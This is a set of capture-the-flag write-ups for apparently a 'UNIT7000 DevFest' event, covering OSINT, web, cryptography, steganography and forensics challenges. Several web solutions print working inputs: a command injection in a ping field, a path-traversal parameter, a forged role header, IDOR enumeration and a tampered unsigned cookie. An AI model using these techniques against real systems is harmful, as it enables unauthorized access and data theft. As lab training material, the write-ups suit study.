# UNIT7000 DevFest CTF — Write-ups

## 1. New Business Venture (OSINT)

**Flag:** `U7{28ARCTRADING_09461090951}`

### Reconnaissance

The challenge gave us a picture of a chicken joy food stall and asked us to identify the company selling a white 3-wheeler.

The stall had signs reading "JoLobee - Chicken Joy - Sarap to the bones" and "JOLO Fried Chicken House." I tried searching the names online, but nothing useful came up.

### Investigation

Since searching the names didn't work, I used Google Images reverse image search to identify the location. It led me to the National Highway in Liloy, Zamboanga del Norte.

I then checked the area using Google Street View and found a tarp advertisement on a street pole near the stall. It was advertising a white TVS King three-wheeler.

### Finding the Details

After zooming in on the advertisement, I found the dealership name and phone number:

- Dealership: 28 ARC TRADING
- Mobile number: 0946-109-0951

### Flag

`U7{28ARCTRADING_09461090951}`

### Tools Used

- Google Images
- Google Street View
- Web browser

### Conclusion

I couldn't find the business through a normal search, so I used reverse image search to locate the stall. From there, I checked Street View and found the advertisement that contained the dealership name and number.

---

## 2. Cards are for Nerds (OSINT)

**Flag:** `U7{ilovecards}`

### Reconnaissance

We were given a ZIP file containing 10 screenshots of Magic: The Gathering cards. The goal was to identify each card, get the first letter of its name in order from 01 to 10, and combine the letters to form the flag.

### Investigation

I used Scryfall to search for each card. Some were easy to identify because of their text, artwork, or card details, while others were more difficult.

| Image | Card identification | Letter |
|---|---|---|
| 01 | Indicate | i |
| 02 | Lightning Strike / Lightning Bolt | l |
| 03 | Opt | o |
| 04 | Vampiric Tutor | v |
| 05 | Elvish Mystic | e |
| 06 | Counterspell | c |
| 07 | Identified through the missing-letter pattern | a |
| 08 | Identified through the missing-letter pattern | r |
| 09 | Dark Ritual | d |
| 10 | Identified through the missing-letter pattern | s |

I had trouble identifying images 07, 08, and 10. Image 07 showed a crate with a bloody handprint, image 08 showed people wearing purple suits, and image 10 showed an old man holding a cane in a garden.

After identifying the other cards, the letters I had were:

`ilovec__d_`

The pattern looked like "ilovecards," so I filled in the missing letters: A, R, and S.

### Flag

`U7{ilovecards}`

### Tools Used

- Scryfall
- Web browser
- Google Image search

### Conclusion

I identified most of the cards using Scryfall and their visible details. For the ones I couldn't identify, the letters from the other cards revealed the word "ilovecards," which helped me complete the flag.

---

## 3. Gatekeeper (Command Injection)

**Flag:** `U7{shells_hide_in_strings_23cce00fc7}`

### Reconnaissance

Gatekeeper was a diagnostics console accessible through port 1337. I connected to it using Netcat:

```bash
nc 172.30.0.2 1337
```

The service had a menu with options like ping and uptime. I focused on the ping option because it accepted user input.

### Testing the Input

I tried different inputs to see what the filter would allow.

| Payload | Result |
|---|---|
| `127.0.0.1` | Normal ping |
| `127.0.0.1$(echo X)` | Command substitution worked |
| `127.0.0.1;echo X` | Blocked |
| `127.0.0.1\|echo X` | Executed `echo X` |
| `127.0.0.1&&echo X` | Blocked |

The pipe character was allowed, so I tried using it to run another command.

### Exploitation

I used the following input to read the flag:

```bash
127.0.0.1|cat ~/flag.txt
```

This returned the contents of `flag.txt`.

### Flag

`U7{shells_hide_in_strings_23cce00fc7}`

### Tools Used

- Netcat
- Terminal

### Conclusion

I tested the ping input until I found a character that wasn't blocked by the filter. Using the pipe allowed me to execute another command and read the flag.

---

## 4. TheFounder (OSINT)

**Flag:** `hunt{p0w3r_b3l0ngs_2d_p30pl3_th4t_t4k3_it}`

**Slug:** `whoishuntsman`  
**Category:** OSINT  
**Difficulty:** Easy  
**Points:** 150

### Reconnaissance

The challenge description mentioned a founder, a hidden secret, and an interactive terminal. The slug `whoishuntsman` led me to search for HuntsmanSec.

I found the GitHub profile:

https://github.com/HuntsmanSec

### Investigation

I checked the profile and found a repository named `HuntsmanSec.github.io`, which hosted the founder's website.

- Repository: https://github.com/HuntsmanSec/HuntsmanSec.github.io
- Website: https://huntsmansec.github.io/

The website had an interactive terminal.

### Exploitation

I opened the terminal and used `ls` to check the available files.

```bash
ls
```

It showed `flag.txt`, so I read it using:

```bash
cat flag.txt
```

The terminal displayed the flag.

### Flag

`hunt{p0w3r_b3l0ngs_2d_p30pl3_th4t_t4k3_it}`

### Tools Used

- Web browser
- GitHub
- Terminal (`ls`, `cat`)

### Conclusion

I followed the `whoishuntsman` clue to HuntsmanSec's GitHub profile, found the website, and used its built-in terminal to read `flag.txt`.

---

## 5. Roster Leak (Web)

**Flag:** `U7{authz_is_per_object_61b5d37df0}`

### Reconnaissance

I opened the challenge website and checked the requests in Developer Tools under the Network tab.

I noticed a request to:

```http
GET /api/users/7
```

I checked the response and found that my own account was user ID 7.

### Enumeration

I started checking the API using different user IDs, going from 7 down to 1.

```text
/api/users/6
/api/users/5
/api/users/4
/api/users/3
/api/users/2
/api/users/1
```

I compared the responses until I found the information needed to solve the challenge.

### Flag

`U7{authz_is_per_object_61b5d37df0}`

### Tools Used

- Browser Developer Tools
- Network tab
- API inspection

### Conclusion

I found the user API through the Network tab, identified my account as ID 7, and checked the other user IDs down to 1. Comparing the responses led me to the flag.

---

## 6. Fort Pilar Archive (Web)

**Flag:** `U7{filters_are_not_paths_56711f5363}`

### Reconnaissance

I opened the challenge website and checked its document viewer. It used a `view.php` page with a `doc` parameter to retrieve documents.

### Exploitation

I tried changing the `doc` parameter to access the flag file.

Payload:

```text
....//flag.txt
```

I used it in the following URL:

https://69b1967aea2e.unit7000.site/view.php?doc=....//flag.txt

The page returned the contents of the flag file.

### Flag

`U7{filters_are_not_paths_56711f5363}`

### Tools Used

- Web browser
- URL manipulation

### Conclusion

I modified the document parameter using `....//flag.txt` and was able to retrieve the flag.

---

## 7. Vinta Dispatch (Web)

**Flag:** `U7{never_trust_the_client_ba8c5c57f6}`

### Reconnaissance

I opened the Vinta Dispatch website and saw the public sailing schedule for three vessels departing from Zamboanga.

I opened Developer Tools using `F12`, went to the Network tab, and filtered for Fetch/XHR requests. I found:

```http
GET /api/dispatch
```

The request returned `200 OK`.

### API Inspection

I opened the Response tab and saw the JSON containing the sailing schedules. I then checked the request headers and noticed:

```text
x-dispatch-role: sailor
```

### Exploitation

I used the browser console to send another request to `/api/dispatch`, but changed the role from `sailor` to `captain`.

```javascript
fetch('/api/dispatch', {
  headers: {
    'x-dispatch-role': 'captain'
  }
})
.then(r => r.json())
.then(console.log)
```

The response revealed the sealed orders along with the flag.

### Flag

`U7{never_trust_the_client_ba8c5c57f6}`

### Tools Used

- Microsoft Edge Developer Tools
- Network tab (Fetch/XHR)
- Browser Console
- JavaScript Fetch API

### Conclusion

I found the dispatch API, checked its headers, and noticed the `x-dispatch-role` value. Changing it from `sailor` to `captain` revealed the sealed orders and the flag.

---

## 8. Field Notebook (OSINT / Geolocation)

**Flag:** `U7{tinago_illigan}`

### Challenge Description

We were given six lines of coordinates and location codes from the Philippines. The goal was to identify the city or municipality for each location, take their first letters in order, and form a word. The final flag format was `U7{word_city}`.

### Reconnaissance

The challenge provided six locations in different formats:

```text
1. 51P YN 18972 43423
2. w9zjhb4sy
3. PK13op20LS
4. 51P 303588 1613490
5. 6QR7456C+WQ
6. $GPGGA,063012.00,1449.8840,N,12017.0100,E,1,09,0.9,11.4,M,47.1,M,,*54
```

We investigated each location and used the first letter of each city or municipality to form a word.

### Investigation

After solving the six locations, the letters spelled `TINAGO`.

We searched for the word online, but at first, we weren't getting anywhere. I remembered Tinago Falls, so we searched for it instead and connected it to Iligan.

That gave us the city needed to complete the flag.

### Flag

`U7{tinago_illigan}`

### Tools Used

- Web browser
- Google Search
- Location searches

### Conclusion

We solved the six locations, took their first letters to form `TINAGO`, and used Tinago Falls to find Iligan and complete the flag.

---

## 9. Shield Wall (Web)

**Flag:** `U7{unsigned_means_untrusted_4adfb8645b}`

### Reconnaissance

I opened Shield Wall and tried accessing the vault, but the server rejected me because my role was `recruit`.

The response was:

```json
{"error":"The vault does not open for a recruit."}
```

### Cookie Inspection

I checked the cookie and found a Base64URL-encoded payload containing the username and role.

Original payload:

```text
eyJ1c2VyIjoicmVjcnVpdCIsInJvbGUiOiJyZWNydWl0In0
```

After decoding it, I got:

```json
{"user":"recruit","role":"recruit"}
```

### Exploitation

I changed the role to `commander` while keeping the username as `recruit`.

```json
{"user":"recruit","role":"commander"}
```

I used Python to encode the modified JSON back into Base64URL.

```python
import base64
import json

data = {"user": "recruit", "role": "commander"}

encoded = base64.urlsafe_b64encode(
    json.dumps(data, separators=(",", ":")).encode()
).decode().rstrip("=")

print("Modified payload:", encoded)
```

The modified payload was:

```text
eyJ1c2VyIjoicmVjcnVpdCIsInJvbGUiOiJjb21tYW5kZXIifQ
```

After using the modified payload, I was able to access the vault and retrieve the flag.

### Flag

`U7{unsigned_means_untrusted_4adfb8645b}`

### Tools Used

- Web browser
- Browser Developer Tools
- Python
- Base64URL encoding

### Conclusion

I decoded the cookie, changed the role from `recruit` to `commander`, and encoded it again. Using the modified payload allowed me to open the vault and retrieve the flag.

---

## 10. Phalanx Cipher (Cryptography)

**Flag:** `U7{short_keys_fall_35721d7ad7}`

### Reconnaissance

The challenge gave us a hexadecimal ciphertext encrypted using a short repeating XOR key. It also gave us a known plaintext prefix because every UNIT7000 flag starts with `U7{`.

Ciphertext:

```text
c93500ef6a14ee7624f76702ef5d1dfd6e17c3314eab304af8351af83506
```

### Exploitation

Since we knew the plaintext started with `U7{`, we used those first three characters to recover the beginning of the XOR key.

We then tried short repeating key lengths until the decrypted text became readable.

Recovered key:

```text
9c 02 7b
```

I used Python to decrypt the ciphertext:

```python
cipher = bytes.fromhex(
    "c93500ef6a14ee7624f76702ef5d1dfd6e17c3314eab304af8351af83506"
)

key = bytes.fromhex("9c027b")

plaintext = bytes(c ^ key[i % len(key)] for i, c in enumerate(cipher))

print(plaintext.decode())
```

The output revealed the flag.

### Flag

`U7{short_keys_fall_35721d7ad7}`

### Tools Used

- Python
- XOR
- Hex decoding

### Conclusion

I used the known `U7{` prefix to recover the repeating XOR key, then decrypted the ciphertext to get the flag.

---

## 11. Shield Metadata (Steganography)

**Flag:** `U7{metadata_tells_all_1160d7d9ac}`

### Reconnaissance

The challenge provided a shield emblem named `shield.png`. The description hinted that there was something hidden in the file itself.

### Investigation

I downloaded the image and checked its metadata using ExifTool.

```bash
exiftool shield.png
```

I found a Base64-encoded string in the Comment field. I copied it and decoded it from Base64, which revealed the flag.

### Flag

`U7{metadata_tells_all_1160d7d9ac}`

### Tools Used

- ExifTool
- Base64 decoder

### Conclusion

I checked the image metadata, found the encoded text in the Comment field, and decoded it to get the flag.

---

## 12. To Print or Not to Print (Misc / Esoteric Programming)

**Flag:** `U7{4ll_th3_w0rld5_4_st4g3}`

### Reconnaissance

The challenge gave us a text file containing code written in an old-timey language. The description hinted that the language was Shakespeare.

### Solution

I downloaded `To Print or Not to Print.txt` and opened an online Shakespeare programming language interpreter.

Interpreter:

https://esolangpark.vercel.app/ide/shakespeare

I pasted the contents of the file into the interpreter and ran it. The output gave me the flag.

### Flag

`U7{4ll_th3_w0rld5_4_st4g3}`

### Tools Used

- Shakespeare Programming Language IDE (Esolang Park)
- Web browser

### Conclusion

I recognized the Shakespeare hint, used an online interpreter to run the script, and got the flag from the output.

---

## 13. HEXtravaganza (Misc)

**Flag:** `U7{f4k3_3ncrypt10n_1s_n0t_r34l}`

### Challenge Description

The ZIP file supposedly had a password, even though I didn't remember setting one. The README opened normally, so it contained clues on what to do.

### Investigation

I decoded the README's clues.

The first clue was Base64, and it mentioned:

> Maybe the password is the friends we made along the way?

The second clue needed Base64 decoding followed by ROT13.

Another clue said:

> My favorite number is 08, but why does my ZIP hex have two 09's?

### Exploitation

I opened the ZIP in a hex editor and found the two `09` values mentioned in the README.

I replaced both `09` values with `08`, saved the file, and reopened the ZIP. It no longer asked for a password, so I was able to extract the contents and get the flag.

### Flag

`U7{f4k3_3ncrypt10n_1s_n0t_r34l}`

### Tools Used

- Base64 decoder
- ROT13 decoder
- Hex editor
- ZIP archive

### Conclusion

I followed the README clues, decoded the text, then edited the ZIP's hexadecimal values. Changing both `09` values to `08` removed the password restriction and let me extract the flag.

---

## 14. Whispers in the Wire (Forensics)

**Flag:** `U7{dn5_15_n0t_ju5t_f0r_n4m35}`

### Reconnaissance

I opened the PCAP file in Wireshark and checked the network traffic. Most of it looked like normal HTTPS traffic, but I noticed unusual DNS queries and one HTTP request to `203.0.113.50`.

### Investigation

I checked the ICMP traffic first, but the payloads were just normal ping patterns.

Next, I looked through the DNS queries and noticed unusual domains with numbered subdomains that seemed to contain hidden data. One of them decoded into a decoy flag, so I continued with the other domain.

I decoded the DNS data, but it needed another layer. I then checked the HTTP traffic and found an `X-Session` header containing:

```text
c4ptur3d
```

I used it as the XOR key to decode the hidden data and retrieve the actual flag.

### Flag

`U7{dn5_15_n0t_ju5t_f0r_n4m35}`

### Tools Used

- Wireshark
- Base64 decoder
- Base32 decoder
- Python (XOR decoding)

### Conclusion

I found suspicious DNS queries in the PCAP, decoded the hidden data, and used the key from the HTTP response to recover the flag.
